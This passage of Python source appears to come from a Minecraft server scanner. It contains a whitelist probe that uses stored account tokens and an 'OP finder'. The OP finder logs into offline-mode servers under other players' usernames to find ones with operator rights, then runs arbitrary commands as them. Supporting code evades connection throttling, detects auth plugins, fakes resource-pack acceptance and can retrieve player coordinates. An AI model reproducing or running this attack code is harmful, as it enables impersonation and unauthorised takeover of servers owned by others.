    """Extract the channel string from a Login Plugin Request (0x04) packet."""
    try:
        _msg_id, pos = read_varint_from_bytes(buf, pos)
        channel, _ = read_mc_string_from_bytes(buf, pos)
        return (channel or "")[:64]
    except Exception:
        return ""


def _throttle_online_whitelist_probe(account=None):
    """Reserve the next Mojang contact slot for this account and IP.

    Cracked/offline probes never call this. Each Mojang contact waits for
    both timers: 20 seconds per account and 10 seconds globally. The timers
    are set when the slot is reserved, before the sessionserver request.
    """
    try:
        key = _account_key(account) if account else ""
    except Exception:
        key = ""
    if not key:
        key = "shared"
    while True:
        with _WHITELIST_ONLINE_THROTTLE_LOCK:
            now = time.monotonic()
            wait = max(_MOJANG_ACCOUNT_NEXT.get(key, 0.0),
                       _MOJANG_GLOBAL_NEXT[0]) - now
            if wait <= 0:
                _MOJANG_ACCOUNT_NEXT[key] = (
                    now + max(0.0, MOJANG_ACCOUNT_PROBE_COOLDOWN))
                _MOJANG_GLOBAL_NEXT[0] = (
                    now + max(0.0, MOJANG_GLOBAL_PROBE_COOLDOWN))
                return
        time.sleep(wait)


def _compute_mod_warning(status_data, version_hint):
    """NeoForge/Forge warning from status data and/or the version string."""
    try:
        loader, detail = detect_modloader_from_status(status_data or {}, version_hint or "")
        if loader:
            return mod_warning_text(loader, detail)
    except Exception:
        pass
    if version_hint and "neoforge" in str(version_hint).lower():
        return mod_warning_text("NeoForge", str(version_hint))
    return ""


def whitelist_login_probe(host, port=25565, account=None, protocol=None, proxy=None, version_hint="", details=None, skip_mojang_throttle=False):
    """Whitelist check using a single login connection when possible.

    Paper and similar servers kick rapid reconnects ("Connection throttled"),
    so this probe deliberately avoids extra game connections:
      - The protocol comes from the scan entry (or a remembered earlier ping).
        A status ping — a different, non-throttled connection type — is only
        used when the protocol is unknown, and once more to recover from a
        version-mismatch disconnect (stale protocol).
      - One Login Start is sent with the selected account's username. Cracked
        servers accept it directly (no Mojang involved); online-mode servers
        answer with an Encryption Request and the Mojang session join runs on
        the same connection. A UUID-less imported account resolves its
        profile and reconnects once before that auth.
      - Anything else is answered without ever contacting Mojang.
    NeoForge/Forge warnings come from the version hint, login plugin channels
    and disconnect text (plus status data when a status ping was needed).
    ``details``, when given, receives ``online_mode=True`` as soon as an
    Encryption Request proves the server requires auth. ``skip_mojang_throttle``
    bypasses the per-account/global Mojang timers for one immediate retry.
    Returns (result, message) with result True/False/None.
    """
    ip_port = f"{host}:{port}"
    status_data = {}
    did_fresh_status = False
    protocol = sanitize_protocol(protocol)
    if protocol is None:
        protocol = _cached_protocol(ip_port)
    if protocol is None:
        # The history DB remembers the last protocol this server spoke.
        # Using it avoids the status ping below, which would be a *second*
        # connection milliseconds before the login -- exactly what Paper's
        # connection-throttle punishes.
        db_protocol = _stored_protocol(ip_port)
        if db_protocol is not None:
            protocol = db_protocol
            _remember_protocol(ip_port, protocol)
    if protocol is None:
        try:
            protocol, _, _, status_data = get_server_status_full(host, port, proxy=proxy)
        except Exception:
            protocol = DEFAULT_STATUS_PROTOCOL
            status_data = {}
        if protocol is not None:
            _remember_protocol(ip_port, protocol)
            _persist_protocol(ip_port, protocol)
        did_fresh_status = True
    protocol = sanitize_protocol(protocol, DEFAULT_STATUS_PROTOCOL)
    mod_warning = _compute_mod_warning(status_data, version_hint)

    def _single_login_attempt(current_protocol):
        """Open the single login connection.

        Returns (result, message, action) where action is "done" or
        "retry_version" (stale protocol: caller refreshes via status, then
        retries once). A Mojang rate limit comes back as "done" with a
        rate-limit message so the verifier can retry another account.
        """
        use_auth_start = bool(account is not None and account.get("uuid"))
        # A second connection is only opened for UUID-less imports
        # (USERNAME:TOKEN never probed) that turn out to be online-mode:
        # resolve the profile, then reconnect once with a proper
        # authenticated Login Start.
        for _conn_index in range(2):
            if use_auth_start:
                login_start = build_authenticated_login_start(account, current_protocol)
                login_name = (account.get("name") or "Player")[:16] or "Player"
            else:
                login_name = ((account or {}).get("name")
                              or OFFLINE_PROBE_NAME)[:16] or OFFLINE_PROBE_NAME
                login_start = build_login_start(login_name, current_protocol)
            sock = None
            compression_threshold = -1
            encrypted = False
            mojang_used = False
            saw_encryption = False
            reconnect_needed = False
            try:
                sock = open_connection(host, port, proxy=proxy, timeout=6)
                sock.settimeout(2.5)
                handshake = (
                    varint_encode(0) +
                    varint_encode(current_protocol) +
                    write_string(host) +
                    struct.pack(">H", port) +
                    varint_encode(2)
                )
                send_mc_packet(sock, handshake)
                send_mc_packet(sock, login_start)

                deadline = time.monotonic() + WHITELIST_PROBE_DEADLINE
                packets = 0
                while True:
                    packets += 1
                    if packets > LOGIN_PACKET_BUDGET:
                        raise ValueError(
                            f"Login packet budget exceeded ({LOGIN_PACKET_BUDGET} packets)")
                    if time.monotonic() > deadline:
                        raise ValueError(
                            f"Login probe timed out after {WHITELIST_PROBE_DEADLINE:g}s")
                    packet_length = recv_varint(sock)
                    if packet_length > PACKET_LENGTH_LIMIT_LOGIN:
                        raise ValueError("Packet too large")
                    packet_data = recv_exact(sock, packet_length)
                    buf = unpack_login_packet(packet_data, compression_threshold)
                    packet_id, pos = read_varint_from_bytes(buf, 0)

                    if packet_id == 0x03:
                        compression_threshold, _ = read_varint_from_bytes(buf, pos)
                        continue

                    if packet_id == 0x01 and not encrypted:
                        saw_encryption = True
                        if details is not None:
                            details["online_mode"] = True
                        server_id, pos = read_mc_string_from_bytes(buf, pos)
                        public_key_bytes, pos = read_mc_byte_array_from_bytes(buf, pos)
                        verify_token, pos = read_mc_byte_array_from_bytes(buf, pos)
                        if account is None:
                            return None, append_mod_warning("No Minecraft account selected (online-mode server needs Mojang auth)", mod_warning), "done"
                        if not account.get("uuid"):
                            resolved, ok, detail = probe_account(account)
                            if not (ok and resolved.get("uuid")):
                                return None, append_mod_warning(f"Token profile lookup failed: {detail}", mod_warning), "done"
                            account.clear()
                            account.update(resolved)
                            upsert_mc_accounts([account])
                        if not use_auth_start:
                            # A UUID-less import reached an encryption
                            # request; reconnect once with the resolved
                            # profile.
                            use_auth_start = True
                            reconnect_needed = True
                            break
                        if not _CRYPTO_AVAILABLE:
                            return None, append_mod_warning(
                                "cryptography or pycryptodome package is not available",
                                mod_warning), "done"
                        if not skip_mojang_throttle:
                            _throttle_online_whitelist_probe(account)
                        public_key = _load_rsa_public_key(public_key_bytes)
                        shared_secret = os.urandom(16)
                        server_hash = minecraft_sha1_hexdigest(
                            server_id.encode("ascii", errors="ignore"),
                            shared_secret,
                            public_key_bytes
                        )
                        try:
                            # Fail fast on 403/429: the caller sleeps the
                            # cooldown with no game connection open, then
                            # retries with a fresh single connection.
                            ensure_minecraft_session_join(account, server_hash, cooldown=0, retries=0)
                        except urllib.error.HTTPError as exc:
                            try:
                                detail = exc.read().decode("utf-8", errors="replace")[:180]
                            except Exception:
                                detail = ""
                            if exc.code in (403, 429):
                                return None, append_mod_warning(
                                    f"Mojang sessionserver rate limited join (HTTP {exc.code})",
                                    mod_warning), "done"
                            return None, append_mod_warning(f"Mojang join failed: HTTP {exc.code}" + (f": {detail}" if detail else ""), mod_warning), "done"
                        except MinecraftSessionError as exc:
                            if "rate limited" in str(exc).lower():
                                return None, append_mod_warning(
                                    f"Mojang sessionserver rate limited join ({exc})",
                                    mod_warning), "done"
                            return None, append_mod_warning(f"Auth/session failed before server login ({exc})", mod_warning), "done"
                        mojang_used = True
                        encrypted_secret = _rsa_encrypt(public_key, shared_secret)
                        encrypted_token = _rsa_encrypt(public_key, verify_token)
                        response = varint_encode(0x01)
                        response += varint_encode(len(encrypted_secret)) + encrypted_secret
                        response += varint_encode(len(encrypted_token)) + encrypted_token
                        send_mc_packet(sock, response)
                        sock = EncryptedSocket(sock, shared_secret)
                        encrypted = True
                        continue

                    if packet_id == 0x00:
                        reason = parse_disconnect_reason(buf, pos)
                        shown_reason = display_text(reason, 200)
                        low = reason.lower()
                        if whitelist_velocity_message(reason):
                            return False, append_mod_warning(
                                f"proxy kick: {shown_reason}", mod_warning), "done"
                        if "whitelist" in low or "white list" in low or "not whitelisted" in low:
                            msg = f"WHITELISTED ({shown_reason})"
                            return True, append_mod_warning(msg, mod_warning), "done"
                        if "throttl" in low:
                            return None, append_mod_warning(f"Connection throttled, retry later ({shown_reason})", mod_warning), "done"
                        if "outdated client" in low or "outdated server" in low:
                            return None, append_mod_warning(f"Version mismatch ({shown_reason})", mod_warning), "retry_version"
                        if (
                            "multiplayer is disabled" in low or
                            "authentication" in low or
                            "invalid session" in low or
                            "verify username" in low or
                            "unverified_username" in low
                        ):
                            return None, append_mod_warning(f"Auth/session rejected ({shown_reason})", mod_warning), "done"
                        # Modded servers often kick here with mod/channel mismatch text.
                        extra_warning = mod_warning
                        for marker in ("neoforge", "forge", "fml", "mod"):
                            if marker in low and marker not in extra_warning.lower():
                                extra_warning = append_mod_warning("", mod_warning_text("NeoForge" if marker == "neoforge" else "Forge", reason)) or extra_warning
                                break
                        msg = f"Not Whitelisted ({shown_reason})"
                        return False, append_mod_warning(msg, extra_warning), "done"

                    if packet_id == 0x02:
                        if saw_encryption:
                            return False, append_mod_warning("Not Whitelisted (login accepted)", mod_warning), "done"
                        msg = "Not Whitelisted (offline login accepted) [offline-mode]"
                        return False, append_mod_warning(msg, mod_warning), "done"

                    if packet_id == 0x04:
                        channel = read_login_plugin_channel(buf, pos)
                        warn = mod_warning
                        loader, _d = detect_modloader_from_channel(channel)
                        if loader:
                            warn = append_mod_warning(warn, mod_warning_text(loader, channel))
                        if whitelist_velocity_message(channel):
                            msg = (f"login plugin request: {channel}; "
                                   "direct joins are blocked by the proxy")
                            return False, append_mod_warning(msg, warn), "done"
                        msg = f"Not Whitelisted (login plugin request{': ' + channel if channel else ''}; no immediate whitelist kick)"
                        return False, append_mod_warning(msg, warn), "done"

                    if packet_id == 0x05:
                        msg = "Not Whitelisted (entered configuration; no immediate whitelist kick)"
                        return False, append_mod_warning(msg, mod_warning), "done"

            except socket.timeout:
                return None, append_mod_warning("Timed out during whitelist probe", mod_warning), "done"
            except Exception as exc:
                return None, append_mod_warning(f"Whitelist probe error: {str(exc)[:80]}", mod_warning), "done"
            finally:
                if sock:
                    try:
                        sock.close()
                    except Exception:
                        pass
            if reconnect_needed:
                continue
            return None, append_mod_warning("Whitelist probe ended unexpectedly", mod_warning), "done"
        return None, append_mod_warning("Minecraft profile UUID is missing; test the token first", mod_warning), "done"

    while True:
        result, message, action = _single_login_attempt(protocol)
        if action == "retry_version" and not did_fresh_status:
            try:
                protocol, _, _, status_data = get_server_status_full(host, port, proxy=proxy)
                protocol = sanitize_protocol(protocol, DEFAULT_STATUS_PROTOCOL)
                _remember_protocol(ip_port, protocol)
                _persist_protocol(ip_port, protocol)
                mod_warning = _compute_mod_warning(status_data, version_hint)
                did_fresh_status = True
            except Exception:
                return result, message
            continue
        return result, message

# ==================== OP FINDER ====================

def _op_finder_ids(protocol):
    """Packet IDs for protocols 772 (1.21.8) through 778 (26.4)."""
    try:
        p = int(protocol)
    except Exception:
        return None
    if p >= 778:
        return {
            "login_options": True,
            "compression_immediate": False,
            "config_known_packs": 15,
            "config_code_of_conduct": 20,
            "play_entity_event": 35,
            "play_position": 74,
            "play_login": 51,
            "play_keep_alive": 46,
            "play_sb_keep_alive": 28,
            "play_chat_command": 7,
            "play_system_chat": 125,
            "play_disconnect": 33,
        }
    if p == 777:
        return {
            "login_options": False,
            "compression_immediate": True,
            "config_known_packs": 15,
            "config_code_of_conduct": 20,
            "play_entity_event": 34,
            "play_position": 73,
            "play_login": 50,
            "play_keep_alive": 45,
            "play_sb_keep_alive": 28,
            "play_chat_command": 7,
            "play_system_chat": 124,
            "play_disconnect": 32,
        }
    if p in (775, 776):
        return {
            "login_options": False,
            "compression_immediate": True,
            "config_known_packs": 14,
            "config_code_of_conduct": 19,
            "play_entity_event": 34,
            "play_position": 72,
            "play_login": 49,
            "play_keep_alive": 44,
            "play_sb_keep_alive": 28,
            "play_chat_command": 7,
            "play_system_chat": 121,
            "play_disconnect": 32,
        }
    if p in (773, 774):
        return {
            "login_options": False,
            "compression_immediate": True,
            "config_known_packs": 14,
            "config_code_of_conduct": 19,
            "play_entity_event": 34,
            "play_position": 70,
            "play_login": 48,
            "play_keep_alive": 43,
            "play_sb_keep_alive": 27,
            "play_chat_command": 6,
            "play_system_chat": 119,
            "play_disconnect": 32,
        }
    if p == 772:
        return {
            "login_options": False,
            "compression_immediate": True,
            "config_known_packs": 14,
            "config_code_of_conduct": None,
            "play_entity_event": 30,
            "play_position": 65,
            "play_login": 43,
            "play_keep_alive": 38,
            "play_sb_keep_alive": 27,
            "play_chat_command": 6,
            "play_system_chat": 114,
            "play_disconnect": 28,
        }
    return None


def _op_whisper_acknowledged(text, token):
    """True when a self-/w probe response echoes its unique nonce."""
    if not text or not token:
        return False
    if _op_looks_like_auth_plugin_message(text):
        return False
    pattern = r"(?<![A-Za-z0-9_])" + re.escape(str(token)) + r"(?![A-Za-z0-9_])"
    return re.search(pattern, text, re.IGNORECASE) is not None


def _op_looks_like_auth_plugin_message(text):
    """Recognize common login/register prompts from cracked auth plugins."""
    if not text:
        return False
    low = text.lower()
    if any(name in low for name in (
            "authme", "nlogin", "librelogin", "loginsecurity", "xauth",
            "fastlogin", "jpremium", "authlib", "bungeeauth")):
        return True
    if any(marker in low for marker in (
            "/login", "/register", "/changepassword", "/change_password",
            "/reg ", "/l ", "/cp ")):
        return True
    patterns = (
        r"please\s+(?:log\s*in|login|register|authenticate)",
        r"(?:you\s+)?(?:must|need\s+to)\s+(?:be\s+)?(?:log\s*in|logged\s*in|login|register|authenticate)",
        r"not\s+logged\s+in",
        r"login\s+required",
        r"authentication\s+required",
        r"authenticate\s+(?:first|to\s+continue)",
    )
    return any(re.search(pattern, low) is not None for pattern in patterns)


def _op_is_throttle_reason(reason):
    low = (reason or "").lower()
    return (
        "throttl" in low
        or "too fast" in low
        or "too many connection" in low
        or ("wait" in low and "reconnect" in low)
        or "rate limit" in low
    )


def _op_is_whitelist_reason(reason):
    low = (reason or "").lower()
    return (
        "whitelist" in low
        or "white list" in low
        or "not whitelisted" in low
        or whitelist_velocity_message(reason)
    )


def _op_send(sock, body, compression_threshold):
    if compression_threshold >= 0:
        if len(body) >= compression_threshold:
            payload = varint_encode(len(body)) + zlib.compress(body)
        else:
            payload = varint_encode(0) + body
    else:
        payload = body
    sock.sendall(varint_encode(len(payload)) + payload)


def _op_recv(sock, compression_threshold):
    packet_length = recv_varint(sock)
    if packet_length < 0 or packet_length > OP_FINDER_PACKET_LIMIT:
        raise ValueError(
            f"Refusing OP finder packet of {packet_length} bytes")
    packet_data = recv_exact(
        sock, packet_length, limit=OP_FINDER_PACKET_LIMIT)
    if compression_threshold >= 0:
        data_len, pos = read_varint_from_bytes(packet_data, 0)
        if data_len == 0:
            buf = packet_data[pos:]
        else:
            if data_len > OP_FINDER_DECOMPRESSED_LIMIT:
                raise ValueError("Decompressed OP finder packet too large")
            buf = bounded_decompress(
                packet_data[pos:], data_len,
                limit=OP_FINDER_DECOMPRESSED_LIMIT)
    else:
        buf = packet_data
    packet_id, pos = read_varint_from_bytes(buf, 0)
    return packet_id, buf, pos


def _op_normalize_commands(commands):
    out = []
    for raw in commands or []:
        if raw is None:
            continue
        for line in str(raw).splitlines():
            command = line.strip()
            if command.startswith("/"):
                command = command[1:].strip()
            if command:
                out.append(command[:1024])
    return out


def _op_run_commands(sock, compression_threshold, commands,
                     command_packet_id=7):
    sent = 0
    error = ""
    for command in commands:
        try:
            body = varint_encode(command_packet_id) + write_string(command)
            _op_send(sock, body, compression_threshold)
            sent += 1
            time.sleep(0.15)
        except Exception as exc:
            error = display_text(str(exc) or "send failed", 160)
            break
    if sent:
        time.sleep(0.2)
    return sent, error


def _op_client_information_body():
    body = bytearray()
    body += varint_encode(0)                 # configuration Client Information id
    body += write_string("en_us")
    body += bytes([2])                       # view distance
    body += varint_encode(0)                 # chat visibility FULL
    body += bytes([1])                       # chat colors
    body += bytes([0])                       # model customisation
    body += varint_encode(1)                 # main hand RIGHT
    body += bytes([0])                       # text filtering enabled
    body += bytes([0])                       # allows listing
    body += varint_encode(0)                 # particle status ALL
    return bytes(body)


def _op_probe(host, port, username, protocol, proxy=None, commands=None,
              claim_commands=None, cancel_event=None, want_coords=False,
              check_auth=False):
    """Log in as one offline username and check the gamemode-switcher permission.

    Returns a dict with ``outcome`` in ``op``/``no_op``/``coords``/
    ``throttled``/``disconnect``/``online``/``error``/``cancelled`` and a
    human-readable ``message``.  With ``want_coords`` the probe returns as
    soon as the server sends the initial player position packet.  If
    ``commands`` are supplied they run only on the first op account
    (coordinated by ``claim_commands``).  When ``cancel_event`` is set after
    an op is found, other in-flight probes exit early.
    """
    ids = _op_finder_ids(protocol)
    if ids is None:
        return {"outcome": "error",
                "message": f"Unsupported protocol {protocol}"}
    if not USERNAME_PATTERN.match(username or ""):
        return {"outcome": "error", "message": "Invalid username"}
    if cancel_event is not None and cancel_event.is_set():
        return {"outcome": "cancelled",
                "message": "Stopped after finding an OP account"}

    sock = None
    compression_threshold = -1
    pending_compression = -1
    try:
        sock = open_connection(
            host, port, proxy=proxy, timeout=OP_FINDER_CONNECT_TIMEOUT)
        sock.settimeout(5.0)
        handshake = (
            varint_encode(0) +
            varint_encode(protocol) +
            write_string(host) +
            struct.pack(">H", port) +
            varint_encode(2)
        )
        sock.sendall(varint_encode(len(handshake)) + handshake)
        login_start = build_login_start(username, protocol)
        sock.sendall(varint_encode(len(login_start)) + login_start)

        state = "login"
        deadline = time.monotonic() + OP_FINDER_PROBE_DEADLINE
        play_deadline = None
        player_id = None
        packets = 0
        check_auth = bool(check_auth and not want_coords)
        auth_passed = not check_auth
        auth_requested = False
        auth_deadline = None
        auth_token = ""
        pending_permission_level = None
        last_play_chat = ""

        def permission_result(level):
            if level >= 2:
                first_op = True
                message = (
                    f"Gamemode switcher allowed "
                    f"(permission level {level})")
                if commands:
                    if (claim_commands is None
                            or claim_commands()):
                        if cancel_event is not None:
                            cancel_event.set()
                        sent, error = _op_run_commands(
                            sock, compression_threshold,
                            commands, ids["play_chat_command"])
                        message += f"; ran {sent} command(s)"
                        if error:
                            message += f"; command error: {error}"
                    else:
                        first_op = False
                        message += "; commands already run"
                elif cancel_event is not None:
                    cancel_event.set()
                return {
                    "outcome": "op",
                    "message": message,
                    "permission_level": level,
                    "first_op": first_op,
                }
            return {
                "outcome": "no_op",
                "message": (
                    f"No gamemode-switcher permission "
                    f"(permission level {level})"),
                "permission_level": level,
            }

        while True:
            if cancel_event is not None and cancel_event.is_set():
                return {"outcome": "cancelled",
                        "message": "Stopped after finding an OP account"}
            now = time.monotonic()
            if (check_auth and not auth_passed and auth_requested
                    and now >= auth_deadline):
                detail = ""
                if last_play_chat:
                    detail = f" (server said: {display_text(last_play_chat, 160)})"
                return {
                    "outcome": "auth_plugin",
                    "message": ("Auth plugin detected: self-whisper probe "
                                f"got no confirmation{detail}"),
                }
            if now > deadline:
                if state == "play" and player_id is not None:
                    if check_auth and not auth_passed:
                        return {
                            "outcome": "auth_plugin",
                            "message": ("Auth plugin detected: self-whisper "
                                        "probe got no confirmation"),
                        }
                    if want_coords:
                        return {"outcome": "error",
                                "message": "No position packet received"}
                    return {"outcome": "no_op",
                            "message": "No gamemode-switcher permission"}
                return {"outcome": "error",
                        "message": "Timed out while checking permissions"}
            if play_deadline is not None and now > play_deadline:
                if check_auth and not auth_passed:
                    # Wait for the self-whisper auth check to resolve first.
                    pass
                elif want_coords:
                    return {"outcome": "error",
                            "message": "No position packet received"}
                else:
                    return {"outcome": "no_op",
                            "message": "No gamemode-switcher permission"}
            packets += 1
            if packets > 2048:
                return {"outcome": "error",
                        "message": "Too many packets during login"}
            recv_timeout = 5.0
            if check_auth and not auth_passed and auth_requested:
                recv_timeout = max(
                    0.05, min(recv_timeout, auth_deadline - now))
            elif (play_deadline is not None and state == "play"
                    and player_id is not None):
                recv_timeout = max(
                    0.05, min(recv_timeout, play_deadline - now))
            sock.settimeout(recv_timeout)
            try:
                packet_id, buf, pos = _op_recv(
                    sock, compression_threshold)
            except socket.timeout:
                if state == "play" and player_id is not None:
                    if check_auth and not auth_passed:
                        detail = ""
                        if last_play_chat:
                            detail = f" (server said: {display_text(last_play_chat, 160)})"
                        return {
                            "outcome": "auth_plugin",
                            "message": ("Auth plugin detected: self-whisper "
                                        f"probe got no confirmation{detail}"),
                        }
                    if want_coords:
                        return {"outcome": "error",
                                "message": "No position packet received"}
                    return {"outcome": "no_op",
                            "message": "No gamemode-switcher permission"}
                return {"outcome": "error",
                        "message": "Timed out during login"}

            if (check_auth and auth_requested and not auth_passed
                    and auth_token
                    and packet_id != ids["play_system_chat"]
                    and auth_token.encode("ascii") in buf):
                # Modern servers deliver /msg output in a chat packet other
                # than system_chat (e.g. disguised_chat), so accept the
                # nonce from any post-login packet payload.
                auth_passed = True
                if play_deadline is not None:
                    play_deadline = max(
                        play_deadline,
                        time.monotonic() + OP_FINDER_PLAY_GRACE)
                if pending_permission_level is not None:
                    return permission_result(pending_permission_level)

            if state == "login":
                if packet_id == 3:  # Set/Setup Compression
                    thr, _ = read_varint_from_bytes(buf, pos)
                    if thr >= 0:
                        if ids["compression_immediate"]:
                            compression_threshold = thr
                        else:
                            pending_compression = thr
                    continue
                if packet_id == 6 and ids["login_options"]:
                    options = buf[pos] if pos < len(buf) else 0
                    if options & 1:
                        return {"outcome": "online",
                                "message": "Server requires Mojang authentication"}
                    if options & 2 and compression_threshold < 0:
                        # Outbound compression is enabled after the reply.
                        _op_send(sock, varint_encode(5),
                                 compression_threshold)
                        if pending_compression >= 0:
                            compression_threshold = pending_compression
                    else:
                        _op_send(sock, varint_encode(5),
                                 compression_threshold)
                    continue
                if packet_id == 2:  # Login Success/Finished
                    if ids["login_options"]:
                        options = buf[-1] if len(buf) > pos else 0
                        # The server enables compression after receiving the
                        # acknowledgement, so this packet is still uncompressed.
                        _op_send(sock, varint_encode(3),
                                 compression_threshold)
                        if options & 1:
                            return {"outcome": "online",
                                    "message": "Server requires Mojang authentication"}
                        if options & 2 and pending_compression >= 0:
                            compression_threshold = pending_compression
                    else:
                        _op_send(sock, varint_encode(3),
                                 compression_threshold)
                    state = "config"
                    _op_send(sock, _op_client_information_body(),
                             compression_threshold)
                    continue
                if packet_id == 1:  # Encryption Request
                    return {"outcome": "online",
                            "message": "Server requires Mojang authentication"}
                if packet_id == 4:  # Login Plugin Request
                    try:
                        transaction_id, p2 = read_varint_from_bytes(
                            buf, pos)
                        channel, _ = read_mc_string_from_bytes(buf, p2)
                    except Exception:
                        transaction_id, channel = 0, ""
                    # Empty answer tells the server we do not implement it.
                    answer = (varint_encode(2) +
                              varint_encode(transaction_id) + b"\x00")
                    _op_send(sock, answer, compression_threshold)
                    continue
                if packet_id == 0:  # Disconnect
                    reason = parse_disconnect_reason(buf, pos)
                    shown = display_text(reason or "Disconnected", 300)
                    if _op_is_throttle_reason(reason):
                        return {"outcome": "throttled", "message": shown}
                    return {"outcome": "disconnect", "message": shown}
                continue

            if state == "config":
                if packet_id == 2:
                    reason = parse_network_component_reason(buf, pos)
                    shown = display_text(reason or "Disconnected", 300)
                    if _op_is_throttle_reason(reason):
                        return {"outcome": "throttled", "message": shown}
                    return {"outcome": "disconnect", "message": shown}
                if packet_id == 3:  # Finish Configuration
                    _op_send(sock, varint_encode(3),
                             compression_threshold)
                    state = "play"
                    continue
                if packet_id == 4:  # Keep Alive
                    _op_send(sock, varint_encode(4) + buf[pos:],
                             compression_threshold)
                    continue
                if packet_id == 5:  # Ping
                    _op_send(sock, varint_encode(5) + buf[pos:],
                             compression_threshold)
                    continue
                if packet_id == ids["config_known_packs"]:
                    _op_send(sock, varint_encode(7) + varint_encode(0),
                             compression_threshold)
                    continue
                if packet_id == ids["config_code_of_conduct"]:
                    _op_send(sock, varint_encode(9),
                             compression_threshold)
                    continue
                if packet_id == 9:  # Resource Pack Push
                    try:
                        if len(buf) - pos >= 16:
                            # Claim successful load: required-resource-pack
                            # servers kick only when the client declines.
                            loaded = (varint_encode(6) +
                                      buf[pos:pos + 16] +
                                      varint_encode(0))
                            _op_send(sock, loaded,
                                     compression_threshold)
                    except Exception:
                        pass
                    continue
                continue

            if state == "play":
                if packet_id == ids["play_disconnect"]:
                    reason = parse_network_component_reason(buf, pos)
                    shown = display_text(reason or "Disconnected", 300)
                    if _op_is_throttle_reason(reason):
                        return {"outcome": "throttled", "message": shown}
                    return {"outcome": "disconnect", "message": shown}
                if packet_id == ids["play_login"]:
                    try:
                        player_id = struct.unpack(
                            ">i", buf[pos:pos + 4])[0]
                    except Exception:
                        player_id = None
                    if check_auth and not auth_requested:
                        # Op Finder logs in before any auth plugin login.
                        # Whisper ourselves a unique nonce and require it to
                        # come back.  Vanilla and most chat plugins deliver
                        # self-whispers; auth plugins block commands until
                        # login, giving silence or a login prompt instead.
                        auth_token = "hi" + secrets.token_hex(4)
                        body = (varint_encode(ids["play_chat_command"])
                                + write_string(
                                    f"w {username} {auth_token}"))
                        _op_send(sock, body, compression_threshold)
                        auth_requested = True
                        auth_deadline = (
                            time.monotonic() + OP_FINDER_AUTH_GRACE)
                    # Do not wait forever for a permission event; an
                    # unprivileged client simply never receives one.
                    if play_deadline is None:
                        grace = (max(OP_FINDER_PLAY_GRACE, 5.0)
                                 if want_coords else OP_FINDER_PLAY_GRACE)
                        play_deadline = time.monotonic() + grace
                    continue
                if packet_id == ids["play_system_chat"]:
                    text = parse_network_component_reason(buf, pos)
                    if check_auth and not auth_passed and text:
                        last_play_chat = text
                        if _op_looks_like_auth_plugin_message(text):
                            return {
                                "outcome": "auth_plugin",
                                "message": (f"Auth plugin detected: "
                                            f"{display_text(text, 200)}"),
                            }
                        if (auth_requested and
                                _op_whisper_acknowledged(text, auth_token)):
                            auth_passed = True
                            if play_deadline is not None:
                                play_deadline = max(
                                    play_deadline,
                                    time.monotonic() + OP_FINDER_PLAY_GRACE)
                            if pending_permission_level is not None:
                                return permission_result(
                                    pending_permission_level)
                    continue
                if want_coords and packet_id == ids["play_position"]:
                    try:
                        p = pos
                        _, p = read_varint_from_bytes(buf, p)
                        if p + 24 > len(buf):
                            continue
                        x, y, z = struct.unpack_from(">ddd", buf, p)
                        return {
                            "outcome": "coords",
                            "message": f"{x:.2f}, {y:.2f}, {z:.2f}",
                            "x": x,
                            "y": y,
                            "z": z,
                        }
                    except Exception:
                        continue
                if packet_id == ids["play_entity_event"]:
                    try:
                        entity_id = struct.unpack(
                            ">i", buf[pos:pos + 4])[0]
                        event_id = struct.unpack(
                            ">b", buf[pos + 4:pos + 5])[0]
                    except Exception:
                        continue
                    if player_id is None or entity_id != player_id:
                        continue
                    if want_coords:
                        continue
                    if 24 <= event_id <= 28:
                        level = event_id - 24
                        if check_auth and not auth_passed:
                            pending_permission_level = level
                            continue
                        return permission_result(level)
                    continue
                if packet_id == ids["play_keep_alive"]:
                    _op_send(sock, varint_encode(ids["play_sb_keep_alive"]) + buf[pos:],
                             compression_threshold)
                    continue
                continue
    except socket.timeout:
        return {"outcome": "error",
                "message": "Timed out during login"}
    except Exception as exc:
        return {"outcome": "error",
                "message": display_text(str(exc) or "Connection failed", 300)}
    finally:
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass


def find_ops(host, port, names, on_status=None, on_result=None,
             stop_event=None, stop_on_op=True, commands=None,
             want_coords=False):
    """Try every seen name on a cracked server and report op permission.

    The first connection runs alone.  The second joins after a short pause so
    Paper-style connection throttling is detected before any parallel batch.
    Once throttled, joins become sequential with 5 s spacing, escalating to
    15 s if still throttled, then giving up on a third throttle.  On servers
    with no throttle, the remaining names join in parallel in batches sized
    to the server's free player slots.

    ``stop_on_op`` defaults to True: once an op account is found, remaining
    checks are abandoned.  Set it to False to test every name anyway.
    ``commands`` are chat commands run on the first op account found, whether
    or not checking stops there.
    """
    def status(message):
        if on_status:
            try:
                on_status(message)
            except Exception:
                pass

    def result(name, outcome, message=""):
        if on_result:
            try:
                on_result(name, outcome, message)
            except Exception:
                pass

    def sleep(delay):
        if delay <= 0:
            return
        if stop_event is not None:
            if stop_event.wait(delay):
                raise InterruptedError("stopped")
        else:
            time.sleep(delay)

    results = {}
    online_noted = False
    norm_commands = _op_normalize_commands(commands)
    cancel_event = threading.Event() if stop_on_op else None

    def note_online_mode():
        nonlocal online_noted
        if online_noted:
            return
        online_noted = True
        try:
            update_server_cracked(
                f"{host}:{port}", "No",
                "ONLINE-MODE (Encryption Request during Op Finder)")
        except Exception:
            pass
    command_lock = threading.Lock()
    commands_claimed = False

    def claim_commands():
        nonlocal commands_claimed
        with command_lock:
            if commands_claimed:
                return False
            commands_claimed = True
            return True

    def finish(ok, error=""):
        return {"ok": bool(ok), "error": error,
                "results": dict(results)}

    try:
        clean_names = []
        seen = set()
        for raw in names or []:
            name = "" if raw is None else str(raw).strip()
            key = name.lower()
            if key in seen:
                continue
            seen.add(key)
            clean_names.append(name)
        valid_names = []
        for name in clean_names:
            if USERNAME_PATTERN.match(name):
                valid_names.append(name)
            else:
                results[name] = "invalid"
                result(name, "invalid", "Invalid Java username")
        if not valid_names:
            return finish(False, "No valid usernames to test")

        total = len(valid_names)
        status(f"Testing {total} name(s) on {host}:{port}")
        protocol, _sample, _hint, status_data = get_server_status_full(
            host, port)
        ids = _op_finder_ids(protocol)
        if ids is None:
            return finish(
                False,
                f"Unsupported server protocol {protocol}; "
                "Op Finder supports protocols 772-778 "
                "(Minecraft 1.21.7-26.4)")
        players = status_data.get("players") or {}
        if not isinstance(players, dict):
            players = {}
        try:
            max_players = int(players.get("max", 0) or 0)
        except Exception:
            max_players = 0
        try:
            online = max(0, int(players.get("online", 0) or 0))
        except Exception:
            online = 0
        if max_players > 0:
            free_slots = max(0, max_players - online)
            if free_slots <= 0:
